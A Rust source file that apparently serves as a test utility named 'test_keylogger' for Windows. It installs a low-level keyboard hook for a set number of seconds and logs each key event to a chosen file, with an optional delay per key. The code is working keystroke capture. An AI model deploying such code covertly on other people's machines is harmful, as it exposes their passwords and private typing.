use std::fs::File;
use std::io::Write;
use std::sync::Mutex;
use std::time::Duration;
use windows_sys::Win32::Foundation::{LPARAM, LRESULT, WPARAM};
use windows_sys::Win32::System::LibraryLoader::GetModuleHandleW;
use windows_sys::Win32::System::Threading::GetCurrentThreadId;
use windows_sys::Win32::UI::WindowsAndMessaging::*;

static LOG: Mutex<Option<File>> = Mutex::new(None);
static DELAY_MS: Mutex<u64> = Mutex::new(0);

unsafe extern "system" fn proc_(code: i32, wparam: WPARAM, lparam: LPARAM) -> LRESULT {
    if code == HC_ACTION as i32 {
        let kb = &*(lparam as *const KBDLLHOOKSTRUCT);
        if kb.vkCode != 0x87 {
            let kind = if wparam as u32 == WM_KEYDOWN || wparam as u32 == WM_SYSKEYDOWN { "DOWN" } else { "UP" };
            let ch = if (0x30..=0x5A).contains(&kb.vkCode) { (kb.vkCode as u8 as char).to_string() } else { String::new() };
            if let Ok(mut f) = LOG.lock() {
                if let Some(f) = f.as_mut() { let _ = writeln!(f, "{kind} vk=0x{:02X} '{ch}'", kb.vkCode); }
            }
        }
        let d = *DELAY_MS.lock().unwrap();
        if d > 0 { std::thread::sleep(Duration::from_millis(d)); }
    }
    CallNextHookEx(std::ptr::null_mut(), code, wparam, lparam)
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 3 {
        eprintln!("test_keylogger <файл_журналу> <секунд> [затримка_мс]");
        std::process::exit(2);
    }
    let secs: f64 = args[2].parse().unwrap_or(10.0);
    *DELAY_MS.lock().unwrap() = args.get(3).and_then(|s| s.parse().ok()).unwrap_or(0);
    *LOG.lock().unwrap() = Some(File::create(&args[1]).expect("журнал"));
    unsafe {
        let hook = SetWindowsHookExW(WH_KEYBOARD_LL, Some(proc_), GetModuleHandleW(std::ptr::null()), 0);
        println!("hook {}", !hook.is_null());
        let tid = GetCurrentThreadId();
        std::thread::spawn(move || {
            std::thread::sleep(Duration::from_secs_f64(secs));
            PostThreadMessageW(tid, WM_QUIT, 0, 0);
        });
        let mut msg: MSG = std::mem::zeroed();
        while GetMessageW(&mut msg, std::ptr::null_mut(), 0, 0) > 0 {}
        UnhookWindowsHookEx(hook);
    }
}
